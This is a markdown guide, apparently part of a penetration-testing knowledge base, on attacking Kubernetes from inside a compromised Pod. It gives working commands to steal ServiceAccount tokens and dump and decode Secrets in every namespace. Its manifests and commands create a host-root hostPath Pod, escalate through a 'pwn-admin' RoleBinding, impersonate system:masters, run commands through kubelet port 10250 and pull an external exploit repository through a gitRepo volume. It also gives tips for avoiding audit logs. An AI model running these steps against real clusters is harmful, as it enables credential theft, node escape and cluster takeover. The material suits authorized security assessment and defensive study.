# K8s RBAC and API Abuse Paths

This document covers API calls, permission assessment, and RBAC abuse paths from inside a Pod or after obtaining a ServiceAccount Token. The priority is to first confirm what the current identity can do, then choose between Secret reading, Pod creation, exec, impersonate, or controller resource injection.

---

## 1. Default Information Inside a Pod

K8s Pods usually auto-mount the ServiceAccount Token, namespace, and CA certificate:

```bash
SA_DIR=/var/run/secrets/kubernetes.io/serviceaccount
TOKEN=$(cat $SA_DIR/token 2>/dev/null)
NAMESPACE=$(cat $SA_DIR/namespace 2>/dev/null)
CA_CERT=$SA_DIR/ca.crt
APISERVER="https://${KUBERNETES_SERVICE_HOST}:${KUBERNETES_SERVICE_PORT}"
```

You can also confirm the API Server and same-namespace services from environment variables:

```bash
env | grep -E 'KUBERNETES_SERVICE|_SERVICE_HOST|_SERVICE_PORT'
```

Environment variables only reflect Services that existed when the Pod was created; Services created later are not auto-injected, so you need to combine DNS or API enumeration.

---

## 2. Simulating API Requests Without kubectl

When `kubectl` is not available in the container, you can use a local `kubectl -v9` to generate an equivalent HTTP request, then substitute the in-Pod API Server and Token.

Workflow:

1. On a machine with kubeconfig, run the target command with `-v9`.
2. Extract the URL, HTTP method, request body, and required headers from the output.
3. Replace the URL host with `$KUBERNETES_SERVICE_HOST:$KUBERNETES_SERVICE_PORT`.
4. Replace `Authorization: Bearer` with the in-Pod SA Token.
5. If there is a body, add `Content-Type: application/json`.

Example: use `SelfSubjectRulesReview` to obtain current namespace permissions:

```bash
curl -sS --cacert "$CA_CERT" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -X POST "$APISERVER/apis/authorization.k8s.io/v1/selfsubjectrulesreviews" \
  --data '{"kind":"SelfSubjectRulesReview","apiVersion":"authorization.k8s.io/v1","spec":{"namespace":"'"$NAMESPACE"'"}}'
```

If CA verification fails but you have confirmed it is a lab/authorized environment, you can temporarily use `-k` for troubleshooting; in formal records, CA verification should be preserved where possible.

---

## 3. Permission Self-Check Priority

First use `kubectl auth can-i --list` or `SelfSubjectRulesReview` to see the full set of permissions, then confirm each high-risk action individually.

```bash
kubectl auth can-i --list
kubectl auth can-i list secrets -n kube-system
kubectl auth can-i create pods -n kube-system
kubectl auth can-i create rolebindings -n default
kubectl auth can-i impersonate users
kubectl auth can-i get nodes/proxy
```

High-risk permissions and their corresponding paths:

| Permission | Value | Follow-up Action |
|---|---|---|
| `list/get secrets` | Read credentials and SA Tokens | Enumerate Secrets across all namespaces |
| `create pods` | Create privileged Pods or mount high-privilege SAs | Node escape / Token theft |
| `pods/exec` | Enter existing Pods | Prioritize kube-system or high-privilege workloads |
| `create/patch rolebindings` | Bind higher privileges | Self-escalate to admin/cluster-admin |
| `impersonate` | Impersonate high-privilege users/groups | Try `system:masters` or high-privilege SAs |
| `get nodes/proxy` | Proxy to kubelet | May bypass the normal `pods/exec` audit path |
| `patch daemonsets/deployments` | Inject controllers | Spread to multiple nodes or high-privilege Pods |

---

## 4. Secrets and ConfigMaps

Secrets/ConfigMaps may appear inside the container as environment variables or read-only tmpfs volumes. From inside the container you cannot determine the source from environment variables alone, so you need to manually inspect variable names and values.

```bash
# Check mounts inside the container
mount | grep -F 'tmpfs' | grep -F 'ro'
find /var/run/secrets -type f 2>/dev/null
find / -maxdepth 4 -type f \( -name '*token*' -o -name '*secret*' -o -name '*.crt' \) 2>/dev/null
```

If RBAC allows listing Secrets:

```bash
kubectl get secrets --all-namespaces
kubectl get secret SECRET_NAME -n NAMESPACE -o json | jq -r '.data | to_entries[] | "\(.key)=\(.value|@base64d)"'
```

Via the API:

```bash
curl -sk -H "Authorization: Bearer $TOKEN" \
  "$APISERVER/api/v1/namespaces/kube-system/secrets/"
```

---

## 5. Pod Creation and badPods Templates

With `create pods` permission, you can create Pods with dangerous securityContext, hostPath, hostPID, or hostNetwork. When using templates like BishopFox badPods, first choose the minimal template based on target permissions and Pod Security restrictions, rather than directly applying `everything-allowed`.

| Template Type | Required Capability | Purpose |
|---|---|---|
| privileged | Creating privileged Pods not blocked by policy | Directly mount the host or use nsenter |
| hostPath | hostPath allowed | Read/write host paths |
| hostPID | hostPID allowed | Enter the host process namespace |
| hostNetwork | hostNetwork allowed | Access node network, Metadata, or local services |
| nothing-allowed | Restricted-permission environment | Verify minimal Pod creation capability |

Example: create a hostPath Pod mounting the host root directory:

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: hostpath-check
  namespace: default
spec:
  containers:
  - name: alpine
    image: alpine
    command: ["sleep", "86400"]
    volumeMounts:
    - mountPath: /host
      name: host-root
  volumes:
  - name: host-root
    hostPath:
      path: /
```

---

## 6. pods/exec and High-Privilege Pods

Having `pods/exec` does not mean you can create new Pods, but you can enter existing Pods. Priority:

1. `kube-system`, `monitoring`, `logging`, `ingress` namespaces.
2. Pods mounting cloud credentials, Registry credentials, or admin kubeconfig.
3. Controller Pods using high-privilege ServiceAccounts.

```bash
kubectl get pods --all-namespaces -o wide
kubectl exec -it POD_NAME -n NAMESPACE -- sh
cat /var/run/secrets/kubernetes.io/serviceaccount/token
```

---

## 7. RoleBinding / ClusterRoleBinding Privilege Escalation

If you can create or patch RoleBinding/ClusterRoleBinding, you can bind the current SA to a higher-privilege role.

```bash
kubectl create rolebinding pwn-admin \
  --clusterrole=admin \
  --serviceaccount="$NAMESPACE:default" \
  -n "$NAMESPACE"
```

If you only have namespace-level RoleBinding permission, you can usually only obtain admin for that namespace; only if you can create ClusterRoleBindings can you potentially obtain cluster-admin directly.

---

## 8. Impersonate Permission

`impersonate` allows using the current Token to impersonate users, groups, or ServiceAccounts. Do not only test `system:masters`; also test real high-privilege SAs.

```bash
kubectl get secrets --as=null --as-group=system:masters
kubectl get pods --as=system:serviceaccount:kube-system:default
```

REST API:

```bash
curl -sk -H "Authorization: Bearer $TOKEN" \
  -H "Impersonate-User: null" \
  -H "Impersonate-Group: system:masters" \
  "$APISERVER/api/v1/namespaces/kube-system/secrets/"
```

---

## 9. Kubelet 10250 / 10255

Port 10255 is a read-only port mainly used for information disclosure; port 10250, if anonymous access or Token permissions are misconfigured, can execute commands.

```bash
# Read-only information
curl -s http://NODE_IP:10255/pods

# List Pods on 10250
curl -sk https://NODE_IP:10250/pods

# Legacy run endpoint
curl -sk https://NODE_IP:10250/run/NAMESPACE/POD/CONTAINER -d 'cmd=id'

# exec endpoint with parameters
curl -Gsk "https://NODE_IP:10250/exec/NAMESPACE/POD/CONTAINER" \
  -d 'input=1' -d 'output=1' -d 'tty=1' -d 'command=id'
```

If API Server auditing is strict but node port 10250 is reachable, `nodes/proxy` permission may also allow bypassing the normal `pods/exec` path; see the nodes/proxy WebSocket section in `cluster-attacks.md`.

---

## 10. gitRepo Volume Code Execution

A `gitRepo` volume pulls content from a specified Git repository when the Pod starts. This type is deprecated but may still be enabled on older clusters or in specific environments. Prerequisites for exploitation:
- The cluster allows the `gitRepo` volume type.
- The current identity can create Pods.
- The target node can reach an attacker-controlled Git repository.

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: gitrepo-check
spec:
  containers:
  - image: alpine:latest
    command: ["sleep", "86400"]
    name: test-container
    volumeMounts:
    - mountPath: /gitrepo
      name: gitvolume
  volumes:
  - name: gitvolume
    gitRepo:
      directory: g/.git
      repository: https://github.com/raesene/repopodexploit.git
      revision: main
```

If Pod creation fails, check the Admission/PodSecurity error to determine whether the volume type is disabled, blocked by policy, or the image pull failed.

---

## 11. KubeHound Attack Path Analysis

KubeHound is suited for attack graph analysis in large clusters, avoiding missed paths from manual enumeration. It is better suited for offline analysis or authorized assessments, not for ad-hoc execution inside a target Pod.

Query directions to focus on:

```text
kh.containers().criticalPaths().count()
kh.endpoints(EndpointExposure.ClusterIP).criticalPaths().count()
kh.endpoints(EndpointExposure.NodeIP).criticalPaths().count()
kh.endpoints(EndpointExposure.External).criticalPaths().count()
kh.services().criticalPaths().count()
```

When a critical path is found for an External/NodeIP exposed service, prioritize returning to `k8s-network-recon` and the corresponding service skill to verify reachability and impact.
